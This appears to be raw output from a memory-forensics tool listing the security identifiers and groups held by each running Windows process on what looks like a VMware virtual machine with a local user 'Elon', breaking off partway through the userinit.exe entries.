420     svchost.exe     S-1-16-16384    System Mandatory Level
420     svchost.exe     S-1-1-0 Everyone
420     svchost.exe     S-1-5-32-545    Users
420     svchost.exe     S-1-5-6 Service
420     svchost.exe     S-1-2-1 Console Logon (Users who are logged onto the physical console)
420     svchost.exe     S-1-5-11        Authenticated Users
420     svchost.exe     S-1-5-15        This Organization
420     svchost.exe     S-1-5-80-1021139062-1866602279-1255292388-1008060685-2498416891 -
420     svchost.exe     S-1-5-80-2970612574-78537857-698502321-558674196-1451644582     DPS
420     svchost.exe     S-1-5-80-639065985-1709096039-2702309040-2770678766-2981280942  -
420     svchost.exe     S-1-5-80-2661322625-712705077-2999183737-3043590567-590698655   pla
420     svchost.exe     S-1-5-5-0-75757 Logon Session
420     svchost.exe     S-1-2-0 Local (Users with the ability to log in locally)
420     svchost.exe     S-1-5-33        Write Restricted
420     svchost.exe     S-1-5-32-1488445330-856673777-1515413738-1380768593-2977925950-2228326386-886087428-2802422674  -
420     svchost.exe     S-1-5-32-383293015-3350740429-1839969850-1819881064-1569454686-4198502490-78857879-1413643331   -
420     svchost.exe     S-1-5-32-2035927579-283314533-3422103930-3587774809-765962649-3034203285-3544878962-607181067   -
420     svchost.exe     S-1-5-32-3659434007-2290108278-1125199667-3679670526-1293081662-2164323352-1777701501-2595986263        -
420     svchost.exe     S-1-5-32-11742800-2107441976-3443185924-4134956905-3840447964-3749968454-3843513199-670971053   -
420     svchost.exe     S-1-5-32-3523901360-1745872541-794127107-675934034-1867954868-1951917511-1111796624-2052600462  -
656     svchost.exe     S-1-5-19        NT Authority
656     svchost.exe     S-1-16-16384    System Mandatory Level
656     svchost.exe     S-1-1-0 Everyone
656     svchost.exe     S-1-5-32-545    Users
656     svchost.exe     S-1-5-6 Service
656     svchost.exe     S-1-2-1 Console Logon (Users who are logged onto the physical console)
656     svchost.exe     S-1-5-11        Authenticated Users
656     svchost.exe     S-1-5-15        This Organization
656     svchost.exe     S-1-5-80-3532809085-2652327567-2620918877-1058261733-582902671  -
656     svchost.exe     S-1-5-80-2078495744-2416903469-4072184685-3943858305-976987417  AppIDSvc
656     svchost.exe     S-1-5-80-2940520708-3855866260-481812779-327648279-1710889582   Dhcp
656     svchost.exe     S-1-5-80-880578595-1860270145-482643319-2788375705-1540778122   eventlog
656     svchost.exe     S-1-5-80-3935728946-315639613-922904133-3250794525-491832002    -
656     svchost.exe     S-1-5-80-172094073-716411664-54255058-185476446-2329512179      lmhosts
656     svchost.exe     S-1-5-80-2381253463-2694003897-3435975801-3559003598-683041300  -
656     svchost.exe     S-1-5-80-2950457502-2299174248-3328245479-1326271200-3113355612 -
656     svchost.exe     S-1-5-80-410965207-2550896871-1717734767-2321332215-3755966139  -
656     svchost.exe     S-1-5-80-3557709225-3446934100-2592608561-3401846376-4273827271 -
656     svchost.exe     S-1-5-80-3098585136-2538892366-1097114017-2832417424-2016953023 -
656     svchost.exe     S-1-5-80-1495648203-2503502111-1597754693-3445174711-1316708627 -
656     svchost.exe     S-1-5-80-2455429942-3131183193-3617688776-595395669-3772047725  WinHttpAutoProxySvc
656     svchost.exe     S-1-5-80-3916113136-2435487254-2535488001-4050622930-2364918814 -
656     svchost.exe     S-1-5-80-3232712927-1625117661-2590453128-1738570065-3637376297 wscsvc
656     svchost.exe     S-1-5-5-0-77010 Logon Session
656     svchost.exe     S-1-2-0 Local (Users with the ability to log in locally)
656     svchost.exe     S-1-5-32-1488445330-856673777-1515413738-1380768593-2977925950-2228326386-886087428-2802422674  -
656     svchost.exe     S-1-5-32-383293015-3350740429-1839969850-1819881064-1569454686-4198502490-78857879-1413643331   -
656     svchost.exe     S-1-5-32-2035927579-283314533-3422103930-3587774809-765962649-3034203285-3544878962-607181067   -
656     svchost.exe     S-1-5-32-3659434007-2290108278-1125199667-3679670526-1293081662-2164323352-1777701501-2595986263        -
656     svchost.exe     S-1-5-32-11742800-2107441976-3443185924-4134956905-3840447964-3749968454-3843513199-670971053   -
656     svchost.exe     S-1-5-32-3523901360-1745872541-794127107-675934034-1867954868-1951917511-1111796624-2052600462  -
1040    svchost.exe     S-1-5-18        Local System
1040    svchost.exe     S-1-16-16384    System Mandatory Level
1040    svchost.exe     S-1-1-0 Everyone
1040    svchost.exe     S-1-5-32-545    Users
1040    svchost.exe     S-1-5-6 Service
1040    svchost.exe     S-1-2-1 Console Logon (Users who are logged onto the physical console)
1040    svchost.exe     S-1-5-11        Authenticated Users
1040    svchost.exe     S-1-5-15        This Organization
1040    svchost.exe     S-1-5-80-1580948945-3239616721-2529237571-3761093093-1214243633 AudioEndpointBuilder
1040    svchost.exe     S-1-5-80-1987853863-1639573247-1110726908-1137832616-3599624523 CscService
1040    svchost.exe     S-1-5-80-2536636004-4072673470-1048721469-2703517266-1433793019 -
1040    svchost.exe     S-1-5-80-1646229720-1474186231-1049421145-3719583575-3014288788 -
1040    svchost.exe     S-1-5-80-3914275374-678031271-1603343729-3906112567-2888048264  -
1040    svchost.exe     S-1-5-80-3787436395-2174616005-3003730137-1094982900-1570567328 dot3svc
1040    svchost.exe     S-1-5-80-1551822644-3134808374-1042292604-2865742758-3851661496 -
1040    svchost.exe     S-1-5-80-2617507558-3328795327-711547822-311560295-1636921165   -
1040    svchost.exe     S-1-5-80-89818136-74175777-88572358-3912780041-2421659406       hidserv
1040    svchost.exe     S-1-5-80-44780642-2200031541-2427509763-915290973-996987375     -
1040    svchost.exe     S-1-5-80-2355113075-3359631449-3346493237-3667020425-1655874352 -
1040    svchost.exe     S-1-5-80-3169048008-2586333165-76651690-3609634147-4147641610   -
1040    svchost.exe     S-1-5-80-2898649604-2335086160-1904548223-3761738420-3855444835 Netman
1040    svchost.exe     S-1-5-80-1999281942-4196217620-51267815-1628483199-606183737    -
1040    svchost.exe     S-1-5-80-1948712186-1330865447-943413596-1669284603-1648638051  PcaSvc
1040    svchost.exe     S-1-5-80-869152694-422618349-3448047118-1397179936-2828741493   -
1040    svchost.exe     S-1-5-80-3355894222-2288616474-3163838539-1515771758-43395969   StorSvc
1040    svchost.exe     S-1-5-80-2483706823-3321877870-553300257-593996131-450212729    -
1040    svchost.exe     S-1-5-80-949921180-3923668869-394927020-528789358-3592448931    TabletInputService
1040    svchost.exe     S-1-5-80-768763963-4214222998-2156221936-2953597973-713500239   TrkWks
1040    svchost.exe     S-1-5-80-2014626298-1656748749-3847481816-918933055-2469338456  UmRdpService
1040    svchost.exe     S-1-5-80-3074984378-4122987768-2130325677-2031866499-3405430279 -
1040    svchost.exe     S-1-5-80-1877308096-3090306141-3032871208-3115266146-1400827410 -
1040    svchost.exe     S-1-5-80-3110303136-3426481729-3186938678-1087894076-2178433439 -
1040    svchost.exe     S-1-5-80-235582178-102246843-358262472-4132936818-1867412993    -
1040    svchost.exe     S-1-5-80-1752088424-1054500994-3489791022-3310831482-3926524968 -
1040    svchost.exe     S-1-5-80-3524758515-3090971750-345616940-2322499744-3530715838  WdiSystemHost
1040    svchost.exe     S-1-5-80-533360197-2630880149-807505739-2151714924-2570839994   -
1040    svchost.exe     S-1-5-80-3981856537-581775623-1136376035-2066872258-409572886   WwanSvc
1040    svchost.exe     S-1-5-5-0-78129 Logon Session
1040    svchost.exe     S-1-2-0 Local (Users with the ability to log in locally)
1040    svchost.exe     S-1-5-32-544    Administrators
1112    svchost.exe     S-1-5-19        NT Authority
1112    svchost.exe     S-1-16-16384    System Mandatory Level
1112    svchost.exe     S-1-1-0 Everyone
1112    svchost.exe     S-1-5-32-545    Users
1112    svchost.exe     S-1-5-6 Service
1112    svchost.exe     S-1-2-1 Console Logon (Users who are logged onto the physical console)
1112    svchost.exe     S-1-5-11        Authenticated Users
1112    svchost.exe     S-1-5-15        This Organization
1112    svchost.exe     S-1-5-80-1264790548-4164306546-4160824920-750804445-3452039388  -
1112    svchost.exe     S-1-5-80-2586557155-168560303-1373426920-983201488-1499765686   bthserv
1112    svchost.exe     S-1-5-80-2195691530-3564058219-2185687823-1858318469-3207429352 -
1112    svchost.exe     S-1-5-80-3433512109-503559027-1389316256-1766580070-2256751264  -
1112    svchost.exe     S-1-5-80-4171086659-1617898341-2870161492-1466607281-2109097600 -
1112    svchost.exe     S-1-5-80-1772571935-1555666882-3369284645-1675012128-2386634627 EventSystem
1112    svchost.exe     S-1-5-80-364023826-931424190-487969545-1024119571-74567675      fdPHost
1112    svchost.exe     S-1-5-80-3655275221-2954682349-3644260495-855223267-1438849333  FontCache
1112    svchost.exe     S-1-5-80-2168654060-3115992504-1782388893-2584760693-2634250426 -
1112    svchost.exe     S-1-5-80-940647296-341435850-43817331-158078607-2483727905      lltdsvc
1112    svchost.exe     S-1-5-80-3635958274-2059881490-2225992882-984577281-633327304   netprofm
1112    svchost.exe     S-1-5-80-2310782386-4237065203-3688974353-390202159-3511571085  nsi
1112    svchost.exe     S-1-5-80-2636612206-2079418197-1004231589-1812192203-4197254245 -
1112    svchost.exe     S-1-5-80-2822507136-3601578665-1013168651-121944544-1825232178  RemoteRegistry
1112    svchost.exe     S-1-5-80-3246321066-2451215914-3422911474-2201726393-166328789  -
1112    svchost.exe     S-1-5-80-3435701886-799518250-3791383489-3228296122-2938884314  SstpSvc
1112    svchost.exe     S-1-5-80-3641914668-2724251012-1186334157-2460844255-322272688  -
1112    svchost.exe     S-1-5-80-3139157870-2983391045-3678747466-658725712-1809340420  WdiServiceHost
1112    svchost.exe     S-1-5-80-324959683-3395802011-921526492-919036580-1730255754    WebClient
1112    svchost.exe     S-1-5-80-3006764832-2469330069-4024865495-2754276538-3243839463 -
1112    svchost.exe     S-1-5-5-0-79745 Logon Session
1112    svchost.exe     S-1-2-0 Local (Users with the ability to log in locally)
1112    svchost.exe     S-1-5-32-1488445330-856673777-1515413738-1380768593-2977925950-2228326386-886087428-2802422674  -
1112    svchost.exe     S-1-5-32-383293015-3350740429-1839969850-1819881064-1569454686-4198502490-78857879-1413643331   -
1112    svchost.exe     S-1-5-32-2035927579-283314533-3422103930-3587774809-765962649-3034203285-3544878962-607181067   -
1112    svchost.exe     S-1-5-32-3659434007-2290108278-1125199667-3679670526-1293081662-2164323352-1777701501-2595986263        -
1112    svchost.exe     S-1-5-32-11742800-2107441976-3443185924-4134956905-3840447964-3749968454-3843513199-670971053   -
1112    svchost.exe     S-1-5-32-3523901360-1745872541-794127107-675934034-1867954868-1951917511-1111796624-2052600462  -
1260    svchost.exe     S-1-5-20        NT Authority
1260    svchost.exe     S-1-16-16384    System Mandatory Level
1260    svchost.exe     S-1-1-0 Everyone
1260    svchost.exe     S-1-5-32-545    Users
1260    svchost.exe     S-1-5-6 Service
1260    svchost.exe     S-1-2-1 Console Logon (Users who are logged onto the physical console)
1260    svchost.exe     S-1-5-11        Authenticated Users
1260    svchost.exe     S-1-5-15        This Organization
1260    svchost.exe     S-1-5-80-242729624-280608522-2219052887-3187409060-2225943459   CryptSvc
1260    svchost.exe     S-1-5-80-859482183-879914841-863379149-1145462774-2388618682    Dnscache
1260    svchost.exe     S-1-5-80-3055155277-3816794035-3994065555-2874236192-2193176987 -
1260    svchost.exe     S-1-5-80-719998295-2833700043-1566817583-4093942769-1414026312  LanmanWorkstation
1260    svchost.exe     S-1-5-80-3141615172-2057878085-1754447212-2405740020-3916490453 NlaSvc
1260    svchost.exe     S-1-5-80-4230913304-2206818457-801678004-120036174-1892434133   TapiSrv
1260    svchost.exe     S-1-5-80-4059739203-877974739-1245631912-527174227-2996563517   Wecsvc
1260    svchost.exe     S-1-5-80-569256582-2953403351-2909559716-1301513147-412116970   WinRM
1260    svchost.exe     S-1-5-5-0-86693 Logon Session
1260    svchost.exe     S-1-2-0 Local (Users with the ability to log in locally)
1452    MemCompression  S-1-5-18        Local System
1452    MemCompression  S-1-5-32-544    Administrators
1452    MemCompression  S-1-1-0 Everyone
1452    MemCompression  S-1-5-11        Authenticated Users
1452    MemCompression  S-1-16-16384    System Mandatory Level
1520    svchost.exe     S-1-5-19        NT Authority
1520    svchost.exe     S-1-16-16384    System Mandatory Level
1520    svchost.exe     S-1-1-0 Everyone
1520    svchost.exe     S-1-5-32-545    Users
1520    svchost.exe     S-1-5-6 Service
1520    svchost.exe     S-1-2-1 Console Logon (Users who are logged onto the physical console)
1520    svchost.exe     S-1-5-11        Authenticated Users
1520    svchost.exe     S-1-5-15        This Organization
1520    svchost.exe     S-1-5-80-2676549577-1911656217-2625096541-4178041876-1366760775 Audiosrv
1520    svchost.exe     S-1-5-5-0-98616 Logon Session
1520    svchost.exe     S-1-2-0 Local (Users with the ability to log in locally)
1520    svchost.exe     S-1-5-32-1488445330-856673777-1515413738-1380768593-2977925950-2228326386-886087428-2802422674  -
1520    svchost.exe     S-1-5-32-383293015-3350740429-1839969850-1819881064-1569454686-4198502490-78857879-1413643331   -
1520    svchost.exe     S-1-5-32-2035927579-283314533-3422103930-3587774809-765962649-3034203285-3544878962-607181067   -
1520    svchost.exe     S-1-5-32-3659434007-2290108278-1125199667-3679670526-1293081662-2164323352-1777701501-2595986263        -
1520    svchost.exe     S-1-5-32-11742800-2107441976-3443185924-4134956905-3840447964-3749968454-3843513199-670971053   -
1520    svchost.exe     S-1-5-32-3523901360-1745872541-794127107-675934034-1867954868-1951917511-1111796624-2052600462  -
1680    svchost.exe     S-1-5-18        Local System
1680    svchost.exe     S-1-16-16384    System Mandatory Level
1680    svchost.exe     S-1-1-0 Everyone
1680    svchost.exe     S-1-5-32-545    Users
1680    svchost.exe     S-1-5-6 Service
1680    svchost.exe     S-1-2-1 Console Logon (Users who are logged onto the physical console)
1680    svchost.exe     S-1-5-11        Authenticated Users
1680    svchost.exe     S-1-5-15        This Organization
1680    svchost.exe     S-1-5-80-3369530244-1263555520-1552818992-544823788-1590281562  -
1680    svchost.exe     S-1-5-80-2744483880-3889877944-846434063-3461941807-3140553215  -
1680    svchost.exe     S-1-5-80-4118144674-975173503-976751360-2062754009-4288402176   -
1680    svchost.exe     S-1-5-80-1874328037-1620432936-4113708365-722077214-3851787529  -
1680    svchost.exe     S-1-5-5-0-106839        Logon Session
1680    svchost.exe     S-1-2-0 Local (Users with the ability to log in locally)
1680    svchost.exe     S-1-5-32-544    Administrators
1688    svchost.exe     S-1-5-19        NT Authority
1688    svchost.exe     S-1-16-16384    System Mandatory Level
1688    svchost.exe     S-1-1-0 Everyone
1688    svchost.exe     S-1-5-32-545    Users
1688    svchost.exe     S-1-5-6 Service
1688    svchost.exe     S-1-2-1 Console Logon (Users who are logged onto the physical console)
1688    svchost.exe     S-1-5-11        Authenticated Users
1688    svchost.exe     S-1-5-15        This Organization
1688    svchost.exe     S-1-5-80-4071458001-3563271761-1846288968-3700919931-3809667977 -
1688    svchost.exe     S-1-5-5-0-107172        Logon Session
1688    svchost.exe     S-1-2-0 Local (Users with the ability to log in locally)
1688    svchost.exe     S-1-5-32-1488445330-856673777-1515413738-1380768593-2977925950-2228326386-886087428-2802422674  -
1688    svchost.exe     S-1-5-32-383293015-3350740429-1839969850-1819881064-1569454686-4198502490-78857879-1413643331   -
1688    svchost.exe     S-1-5-32-2035927579-283314533-3422103930-3587774809-765962649-3034203285-3544878962-607181067   -
1688    svchost.exe     S-1-5-32-3659434007-2290108278-1125199667-3679670526-1293081662-2164323352-1777701501-2595986263        -
1688    svchost.exe     S-1-5-32-11742800-2107441976-3443185924-4134956905-3840447964-3749968454-3843513199-670971053   -
1688    svchost.exe     S-1-5-32-3523901360-1745872541-794127107-675934034-1867954868-1951917511-1111796624-2052600462  -
1696    svchost.exe     S-1-5-19        NT Authority
1696    svchost.exe     S-1-16-16384    System Mandatory Level
1696    svchost.exe     S-1-1-0 Everyone
1696    svchost.exe     S-1-5-32-545    Users
1696    svchost.exe     S-1-5-6 Service
1696    svchost.exe     S-1-2-1 Console Logon (Users who are logged onto the physical console)
1696    svchost.exe     S-1-5-11        Authenticated Users
1696    svchost.exe     S-1-5-15        This Organization
1696    svchost.exe     S-1-5-80-4155767994-3874329934-3800885181-2130851812-726865888  -
1696    svchost.exe     S-1-5-5-0-107468        Logon Session
1696    svchost.exe     S-1-2-0 Local (Users with the ability to log in locally)
1696    svchost.exe     S-1-5-32-1488445330-856673777-1515413738-1380768593-2977925950-2228326386-886087428-2802422674  -
1696    svchost.exe     S-1-5-32-383293015-3350740429-1839969850-1819881064-1569454686-4198502490-78857879-1413643331   -
1696    svchost.exe     S-1-5-32-2035927579-283314533-3422103930-3587774809-765962649-3034203285-3544878962-607181067   -
1696    svchost.exe     S-1-5-32-3659434007-2290108278-1125199667-3679670526-1293081662-2164323352-1777701501-2595986263        -
1696    svchost.exe     S-1-5-32-11742800-2107441976-3443185924-4134956905-3840447964-3749968454-3843513199-670971053   -
1696    svchost.exe     S-1-5-32-3523901360-1745872541-794127107-675934034-1867954868-1951917511-1111796624-2052600462  -
1864    spoolsv.exe     S-1-5-18        Local System
1864    spoolsv.exe     S-1-16-16384    System Mandatory Level
1864    spoolsv.exe     S-1-1-0 Everyone
1864    spoolsv.exe     S-1-5-32-545    Users
1864    spoolsv.exe     S-1-5-6 Service
1864    spoolsv.exe     S-1-2-1 Console Logon (Users who are logged onto the physical console)
1864    spoolsv.exe     S-1-5-11        Authenticated Users
1864    spoolsv.exe     S-1-5-15        This Organization
1864    spoolsv.exe     S-1-5-80-3951239711-1671533544-1416304335-3763227691-3930497994 Spooler
1864    spoolsv.exe     S-1-5-5-0-114589        Logon Session
1864    spoolsv.exe     S-1-2-0 Local (Users with the ability to log in locally)
1864    spoolsv.exe     S-1-5-32-544    Administrators
1944    svchost.exe     S-1-5-19        NT Authority
1944    svchost.exe     S-1-16-16384    System Mandatory Level
1944    svchost.exe     S-1-1-0 Everyone
1944    svchost.exe     S-1-5-32-545    Users
1944    svchost.exe     S-1-5-6 Service
1944    svchost.exe     S-1-2-1 Console Logon (Users who are logged onto the physical console)
1944    svchost.exe     S-1-5-11        Authenticated Users
1944    svchost.exe     S-1-5-15        This Organization
1944    svchost.exe     S-1-5-80-1383147646-27650227-2710666058-1662982300-1023958487   BFE
1944    svchost.exe     S-1-5-80-3088073201-1464728630-1879813800-1107566885-823218052  MpsSvc
1944    svchost.exe     S-1-5-5-0-128666        Logon Session
1944    svchost.exe     S-1-2-0 Local (Users with the ability to log in locally)
1944    svchost.exe     S-1-5-33        Write Restricted
1944    svchost.exe     S-1-5-32-1488445330-856673777-1515413738-1380768593-2977925950-2228326386-886087428-2802422674  -
1944    svchost.exe     S-1-5-32-383293015-3350740429-1839969850-1819881064-1569454686-4198502490-78857879-1413643331   -
1944    svchost.exe     S-1-5-32-2035927579-283314533-3422103930-3587774809-765962649-3034203285-3544878962-607181067   -
1944    svchost.exe     S-1-5-32-3659434007-2290108278-1125199667-3679670526-1293081662-2164323352-1777701501-2595986263        -
1944    svchost.exe     S-1-5-32-11742800-2107441976-3443185924-4134956905-3840447964-3749968454-3843513199-670971053   -
1944    svchost.exe     S-1-5-32-3523901360-1745872541-794127107-675934034-1867954868-1951917511-1111796624-2052600462  -
1952    svchost.exe     S-1-5-19        NT Authority
1952    svchost.exe     S-1-16-16384    System Mandatory Level
1952    svchost.exe     S-1-1-0 Everyone
1952    svchost.exe     S-1-5-32-545    Users
1952    svchost.exe     S-1-5-6 Service
1952    svchost.exe     S-1-2-1 Console Logon (Users who are logged onto the physical console)
1952    svchost.exe     S-1-5-11        Authenticated Users
1952    svchost.exe     S-1-5-15        This Organization
1952    svchost.exe     S-1-5-80-3316959809-2577409367-488518535-1805171532-1438653141  -
1952    svchost.exe     S-1-5-80-3765985997-1043742756-2756022526-3497566756-2081646175 -
1952    svchost.exe     S-1-5-5-0-129192        Logon Session
1952    svchost.exe     S-1-2-0 Local (Users with the ability to log in locally)
1952    svchost.exe     S-1-5-32-1488445330-856673777-1515413738-1380768593-2977925950-2228326386-886087428-2802422674  -
1952    svchost.exe     S-1-5-32-383293015-3350740429-1839969850-1819881064-1569454686-4198502490-78857879-1413643331   -
1952    svchost.exe     S-1-5-32-2035927579-283314533-3422103930-3587774809-765962649-3034203285-3544878962-607181067   -
1952    svchost.exe     S-1-5-32-3659434007-2290108278-1125199667-3679670526-1293081662-2164323352-1777701501-2595986263        -
1952    svchost.exe     S-1-5-32-11742800-2107441976-3443185924-4134956905-3840447964-3749968454-3843513199-670971053   -
1952    svchost.exe     S-1-5-32-3523901360-1745872541-794127107-675934034-1867954868-1951917511-1111796624-2052600462  -
2080    svchost.exe     S-1-5-18        Local System
2080    svchost.exe     S-1-16-16384    System Mandatory Level
2080    svchost.exe     S-1-1-0 Everyone
2080    svchost.exe     S-1-5-32-545    Users
2080    svchost.exe     S-1-5-6 Service
2080    svchost.exe     S-1-2-1 Console Logon (Users who are logged onto the physical console)
2080    svchost.exe     S-1-5-11        Authenticated Users
2080    svchost.exe     S-1-5-15        This Organization
2080    svchost.exe     S-1-5-80-2620808479-2171380039-3191355562-2070425692-3097948119 -
2080    svchost.exe     S-1-5-5-0-164594        Logon Session
2080    svchost.exe     S-1-2-0 Local (Users with the ability to log in locally)
2080    svchost.exe     S-1-5-32-544    Administrators
2216    wlms.exe        S-1-5-18        Local System
2216    wlms.exe        S-1-5-32-544    Administrators
2216    wlms.exe        S-1-1-0 Everyone
2216    wlms.exe        S-1-5-11        Authenticated Users
2216    wlms.exe        S-1-16-16384    System Mandatory Level
2232    vm3dservice.ex  S-1-5-18        Local System
2232    vm3dservice.ex  S-1-5-32-544    Administrators
2232    vm3dservice.ex  S-1-1-0 Everyone
2232    vm3dservice.ex  S-1-5-11        Authenticated Users
2232    vm3dservice.ex  S-1-16-16384    System Mandatory Level
2248    vmtoolsd.exe    S-1-5-18        Local System
2248    vmtoolsd.exe    S-1-5-32-544    Administrators
2248    vmtoolsd.exe    S-1-1-0 Everyone
2248    vmtoolsd.exe    S-1-5-11        Authenticated Users
2248    vmtoolsd.exe    S-1-16-16384    System Mandatory Level
2256    VGAuthService.  S-1-5-18        Local System
2256    VGAuthService.  S-1-5-32-544    Administrators
2256    VGAuthService.  S-1-1-0 Everyone
2256    VGAuthService.  S-1-5-11        Authenticated Users
2256    VGAuthService.  S-1-16-16384    System Mandatory Level
2272    MsMpEng.exe     S-1-5-18        Local System
2272    MsMpEng.exe     S-1-16-16384    System Mandatory Level
2272    MsMpEng.exe     S-1-1-0 Everyone
2272    MsMpEng.exe     S-1-5-32-545    Users
2272    MsMpEng.exe     S-1-5-6 Service
2272    MsMpEng.exe     S-1-2-1 Console Logon (Users who are logged onto the physical console)
2272    MsMpEng.exe     S-1-5-11        Authenticated Users
2272    MsMpEng.exe     S-1-5-15        This Organization
2272    MsMpEng.exe     S-1-5-80-1913148863-3492339771-4165695881-2087618961-4109116736 WinDefend
2272    MsMpEng.exe     S-1-5-5-0-167171        Logon Session
2272    MsMpEng.exe     S-1-2-0 Local (Users with the ability to log in locally)
2272    MsMpEng.exe     S-1-5-32-544    Administrators
2388    vm3dservice.ex  S-1-5-18        Local System
2388    vm3dservice.ex  S-1-5-32-544    Administrators
2388    vm3dservice.ex  S-1-1-0 Everyone
2388    vm3dservice.ex  S-1-5-11        Authenticated Users
2388    vm3dservice.ex  S-1-16-16384    System Mandatory Level
2736    dllhost.exe     S-1-5-18        Local System
2736    dllhost.exe     S-1-16-16384    System Mandatory Level
2736    dllhost.exe     S-1-1-0 Everyone
2736    dllhost.exe     S-1-5-32-545    Users
2736    dllhost.exe     S-1-5-6 Service
2736    dllhost.exe     S-1-2-1 Console Logon (Users who are logged onto the physical console)
2736    dllhost.exe     S-1-5-11        Authenticated Users
2736    dllhost.exe     S-1-5-15        This Organization
2736    dllhost.exe     S-1-5-80-593875016-1044814911-1112741138-2143646632-2690613739  COMSysApp
2736    dllhost.exe     S-1-5-5-0-214253        Logon Session
2736    dllhost.exe     S-1-2-0 Local (Users with the ability to log in locally)
2736    dllhost.exe     S-1-5-32-544    Administrators
2828    WmiPrvSE.exe    S-1-5-20        NT Authority
2828    WmiPrvSE.exe    S-1-16-16384    System Mandatory Level
2828    WmiPrvSE.exe    S-1-1-0 Everyone
2828    WmiPrvSE.exe    S-1-5-32-545    Users
2828    WmiPrvSE.exe    S-1-5-6 Service
2828    WmiPrvSE.exe    S-1-2-1 Console Logon (Users who are logged onto the physical console)
2828    WmiPrvSE.exe    S-1-5-11        Authenticated Users
2828    WmiPrvSE.exe    S-1-5-15        This Organization
2828    WmiPrvSE.exe    S-1-5-86-615999462-62705297-2911207457-59056572-3668589837      WMI (Network Service)
2828    WmiPrvSE.exe    S-1-5-5-0-217395        Logon Session
2856    msdtc.exe       S-1-5-20        NT Authority
2856    msdtc.exe       S-1-16-16384    System Mandatory Level
2856    msdtc.exe       S-1-1-0 Everyone
2856    msdtc.exe       S-1-5-32-545    Users
2856    msdtc.exe       S-1-5-6 Service
2856    msdtc.exe       S-1-2-1 Console Logon (Users who are logged onto the physical console)
2856    msdtc.exe       S-1-5-11        Authenticated Users
2856    msdtc.exe       S-1-5-15        This Organization
2856    msdtc.exe       S-1-5-80-3960419045-2460139048-4046793004-1809597027-2250574426 MSDTC
2856    msdtc.exe       S-1-5-5-0-218609        Logon Session
2856    msdtc.exe       S-1-2-0 Local (Users with the ability to log in locally)
2956    svchost.exe     S-1-5-18        Local System
2956    svchost.exe     S-1-16-16384    System Mandatory Level
2956    svchost.exe     S-1-1-0 Everyone
2956    svchost.exe     S-1-5-32-545    Users
2956    svchost.exe     S-1-5-6 Service
2956    svchost.exe     S-1-2-1 Console Logon (Users who are logged onto the physical console)
2956    svchost.exe     S-1-5-11        Authenticated Users
2956    svchost.exe     S-1-5-15        This Organization
2956    svchost.exe     S-1-5-80-1949724575-2387902436-65106593-1201171665-3967308604   -
2956    svchost.exe     S-1-5-80-65843127-2189646064-2697706863-2125155322-3141006483   -
2956    svchost.exe     S-1-5-5-0-225554        Logon Session
2956    svchost.exe     S-1-2-0 Local (Users with the ability to log in locally)
2956    svchost.exe     S-1-5-32-544    Administrators
3216    sihost.exe      S-1-5-21-3274565340-3808842250-3617890653-1001  Elon
3216    sihost.exe      S-1-5-21-3274565340-3808842250-3617890653-513   Domain Users
3216    sihost.exe      S-1-1-0 Everyone
3216    sihost.exe      S-1-5-114       Local Account (Member of Administrators)
3216    sihost.exe      S-1-5-32-544    Administrators
3216    sihost.exe      S-1-5-32-545    Users
3216    sihost.exe      S-1-5-4 Interactive
3216    sihost.exe      S-1-2-1 Console Logon (Users who are logged onto the physical console)
3216    sihost.exe      S-1-5-11        Authenticated Users
3216    sihost.exe      S-1-5-15        This Organization
3216    sihost.exe      S-1-5-113       Local Account
3216    sihost.exe      S-1-5-5-0-277248        Logon Session
3216    sihost.exe      S-1-2-0 Local (Users with the ability to log in locally)
3216    sihost.exe      S-1-5-64-10     NTLM Authentication
3216    sihost.exe      S-1-16-8192     Medium Mandatory Level
3252    svchost.exe     S-1-5-21-3274565340-3808842250-3617890653-1001  Elon
3252    svchost.exe     S-1-5-21-3274565340-3808842250-3617890653-513   Domain Users
3252    svchost.exe     S-1-1-0 Everyone
3252    svchost.exe     S-1-5-114       Local Account (Member of Administrators)
3252    svchost.exe     S-1-5-32-544    Administrators
3252    svchost.exe     S-1-5-32-545    Users
3252    svchost.exe     S-1-5-4 Interactive
3252    svchost.exe     S-1-2-1 Console Logon (Users who are logged onto the physical console)
3252    svchost.exe     S-1-5-11        Authenticated Users
3252    svchost.exe     S-1-5-15        This Organization
3252    svchost.exe     S-1-5-113       Local Account
3252    svchost.exe     S-1-5-5-0-277248        Logon Session
3252    svchost.exe     S-1-2-0 Local (Users with the ability to log in locally)
3252    svchost.exe     S-1-5-64-10     NTLM Authentication
3252    svchost.exe     S-1-16-8192     Medium Mandatory Level
3316    taskhostw.exe   S-1-5-21-3274565340-3808842250-3617890653-1001  Elon
3316    taskhostw.exe   S-1-5-21-3274565340-3808842250-3617890653-513   Domain Users
3316    taskhostw.exe   S-1-1-0 Everyone
3316    taskhostw.exe   S-1-5-114       Local Account (Member of Administrators)
3316    taskhostw.exe   S-1-5-32-544    Administrators
3316    taskhostw.exe   S-1-5-32-545    Users
3316    taskhostw.exe   S-1-5-4 Interactive
3316    taskhostw.exe   S-1-2-1 Console Logon (Users who are logged onto the physical console)
3316    taskhostw.exe   S-1-5-11        Authenticated Users
3316    taskhostw.exe   S-1-5-15        This Organization
3316    taskhostw.exe   S-1-5-113       Local Account
3316    taskhostw.exe   S-1-5-5-0-277248        Logon Session
3316    taskhostw.exe   S-1-2-0 Local (Users with the ability to log in locally)
3316    taskhostw.exe   S-1-5-64-10     NTLM Authentication
3316    taskhostw.exe   S-1-16-8192     Medium Mandatory Level
3504    ctfmon.exe      S-1-5-21-3274565340-3808842250-3617890653-1001  Elon
3504    ctfmon.exe      S-1-5-21-3274565340-3808842250-3617890653-513   Domain Users
3504    ctfmon.exe      S-1-1-0 Everyone
3504    ctfmon.exe      S-1-5-114       Local Account (Member of Administrators)
3504    ctfmon.exe      S-1-5-32-544    Administrators
3504    ctfmon.exe      S-1-5-32-545    Users
3504    ctfmon.exe      S-1-5-4 Interactive
3504    ctfmon.exe      S-1-2-1 Console Logon (Users who are logged onto the physical console)
3504    ctfmon.exe      S-1-5-11        Authenticated Users
3504    ctfmon.exe      S-1-5-15        This Organization
3504    ctfmon.exe      S-1-5-113       Local Account
3504    ctfmon.exe      S-1-5-5-0-277248        Logon Session
3504    ctfmon.exe      S-1-2-0 Local (Users with the ability to log in locally)
3504    ctfmon.exe      S-1-5-64-10     NTLM Authentication
3504    ctfmon.exe      S-1-16-12288    High Mandatory Level
3616    userinit.exe    S-1-5-21-3274565340-3808842250-3617890653-1001  Elon
3616    userinit.exe    S-1-5-21-3274565340-3808842250-3617890653-513   Domain Users
3616    userinit.exe    S-1-1-0 Everyone
3616    userinit.exe    S-1-5-114       Local Account (Member of Administrators)
